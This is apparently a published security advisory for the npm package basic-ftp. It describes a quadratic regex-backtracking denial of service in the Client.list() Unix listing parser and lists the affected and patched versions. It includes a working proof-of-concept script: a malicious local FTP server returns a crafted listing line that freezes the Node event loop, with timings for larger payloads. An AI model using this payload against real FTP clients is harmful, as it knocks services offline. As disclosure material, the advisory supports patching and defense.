---
title: Quadratic-time CPU denial of service in Client.list() Unix directory-listing parser (RE_LINE backtracking)
summary: List a directory on a malicious FTP server and one crafted line in the reply can freeze your whole Node process for as long as the server likes.
ghsa: GHSA-c475-qrg2-pj4r
cve: CVE-2026-102990
repo: patrickjuchli/basic-ftp
severity: high
cwes: [CWE-1333]
ecosystem: npm
packages:
  - { name: basic-ftp, affected: '<= 6.2.0', patched: 6.2.1 }
fixes:
  - https://github.com/patrickjuchli/basic-ftp/commit/d0d9e07c56e519587bb50532ac6eadbb0cb0cfe9
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: patrickjuchli, role: coordinator }
  - { login: patrickjuchli, role: remediation_developer }
timeline:
  - { date: 2026-08-26, event: reported }
  - { date: 2026-08-26, event: triaged }
  - { date: 2026-08-26, event: patched }
  - { date: 2026-08-27, event: released, note: 6.2.1 }
  - { date: 2026-08-27, event: published }
  - { date: 2026-09-29, event: cve }
  - { date: 2026-10-01, event: reviewed }
links:
  - { label: 6.2.1 release notes, url: 'https://github.com/patrickjuchli/basic-ftp/releases/tag/v6.2.1' }
  - { label: 'The earlier Client.list() memory DoS (GHSA-rp42-5vxx-qpwr)', url: 'https://github.com/patrickjuchli/basic-ftp/security/advisories/GHSA-rp42-5vxx-qpwr' }
---

## Summary

`Client.list()` parses the server's directory listing with the Unix-style parser in `parseListUnix.js`. Its `RE_LINE` regex has two adjacent `(\S+(?:\s\S+)*)` groups (owner name, then group name) followed by a required numeric size group. When a line starts with a valid listing prefix but the tokens after it never satisfy the size and date fields, the engine backtracks over every way of splitting those tokens between the two groups before it can fail, so matching one line costs roughly O(n²) in the line's length.

The server whose directory a client lists controls that listing, so it can return one line that pins the Node.js event loop for as long as it likes. `parseList()` picks the parser from the last non-blank line only, then runs it on every line, so a normal line placed last selects the Unix parser and a crafted line earlier hits the quadratic match.

## Proof of concept

`npm i basic-ftp && node repro.js`:

```js
const net = require("net"), ftp = require("basic-ftp");
const KB = Number(process.env.LINE_KB || 128);
const payload = "-rw-r--r-- 1 " + "a ".repeat((KB * 1024 - 13) / 2) + "!";
const listing = payload + "\r\n-rw-r--r-- 1 owner group 42 Jan 1 2020 file.txt\r\n";
const server = net.createServer(c => {
  c.setEncoding("latin1"); c.write("220 ok\r\n"); let buf = "";
  c.on("data", d => { buf += d; let i;
    while ((i = buf.indexOf("\r\n")) !== -1) {
      const cmd = buf.slice(0, i).toUpperCase(); buf = buf.slice(i + 2);
      if (cmd.startsWith("USER")) c.write("331 .\r\n");
      else if (cmd.startsWith("PASS")) c.write("230 .\r\n");
      else if (cmd.startsWith("FEAT")) c.write("211-x\r\n UTF8\r\n211 End\r\n");
      else if (cmd.startsWith("EPSV")) { const ds = net.createServer(s => { s.write(listing); s.end(); });
        ds.listen(0, "127.0.0.1", () => c.write(`229 (|||${ds.address().port}|)\r\n`)); }
      else if (cmd.startsWith("LIST")) { c.write("150 .\r\n"); setTimeout(() => c.write("226 .\r\n"), 50); }
      else c.write("200 .\r\n"); } });
});
server.listen(0, "127.0.0.1", async () => {
  const client = new ftp.Client(0);
  await client.access({ host: "127.0.0.1", port: server.address().port, user: "x", password: "y" });
  let beats = 0; const hb = setInterval(() => beats++, 1000); const t = Date.now();
  await client.list(); clearInterval(hb);
  console.log(`list() blocked ${(Date.now() - t) / 1000}s; heartbeats fired: ${beats}`);
  process.exit(0);
});
```

Prints `list() blocked 39.75s; heartbeats fired: 0`, versus ~0.06s for a normal listing. The event loop is frozen the whole time. Cost is quadratic: 32 KB ≈ 2.4s, 64 KB ≈ 9.6s, 128 KB ≈ 39s. `maxListingBytes` defaults to 40 MB, so a single line can be far larger, and ~1 MB already blocks for tens of minutes.

## Impact

One directory listing freezes the whole process, under default options, through the primary API. This is the same "malicious FTP server causes client-side denial of service" shape as GHSA-rp42-5vxx-qpwr, also in `Client.list()` and rated high. The byte cap added there bounds memory, not the parser's CPU cost.

## Uncertainty

Verified on 6.2.0 (latest). Severity depends on deployment: an app that connects once, interactively, to a trusted server is closer to medium; one that polls servers, or where a configured server is later compromised, matches the prior advisory's high. I'll leave the CVSS to you. The DOS-style parser in `parseListDOS.js` has a similar unanchored regex and may share this, so it's worth covering in the same fix, though I only reproduced the Unix path.
